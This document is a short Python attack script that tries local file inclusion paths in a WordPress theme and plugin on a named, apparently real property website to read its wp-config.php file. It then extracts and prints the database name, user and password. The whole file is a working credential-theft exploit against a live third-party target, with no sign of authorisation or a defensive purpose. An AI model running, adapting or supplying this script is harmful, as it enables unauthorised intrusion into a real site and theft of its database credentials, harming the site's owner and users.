#!/usr/bin/env python3
"""
Extract wp-config.php via LFI
"""

import requests
import re

target = "https://www.tysons.co.ke/properties"

# LFI vectors
lfi_vectors = [
    f"{target}/wp-content/themes/listivo/index.php?p=../../../../wp-config.php",
    f"{target}/wp-content/themes/listivo/header.php?file=../../../../wp-config.php",
    f"{target}/wp-content/plugins/listivo-core/classes/loader.php?file=../../../../wp-config.php",
    f"{target}/?page=../../../../wp-config.php",
    f"{target}/?file=../../../../wp-config.php",
]

for vector in lfi_vectors:
    try:
        response = requests.get(vector, timeout=5)
        if response.status_code == 200:
            if "DB_NAME" in response.text and "DB_PASSWORD" in response.text:
                print(f"[!] wp-config.php found at: {vector}")
                
                # Extract credentials
                db_name = re.search(r"define\(\s*['\"]DB_NAME['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);", response.text)
                db_user = re.search(r"define\(\s*['\"]DB_USER['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);", response.text)
                db_pass = re.search(r"define\(\s*['\"]DB_PASSWORD['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);", response.text)
                
                if db_name:
                    print(f"    Database: {db_name.group(1)}")
                if db_user:
                    print(f"    User: {db_user.group(1)}")
                if db_pass:
                    print(f"    Password: {db_pass.group(1)}")
                
                break
    except Exception as e:
        print(f"[-] Error: {e}")
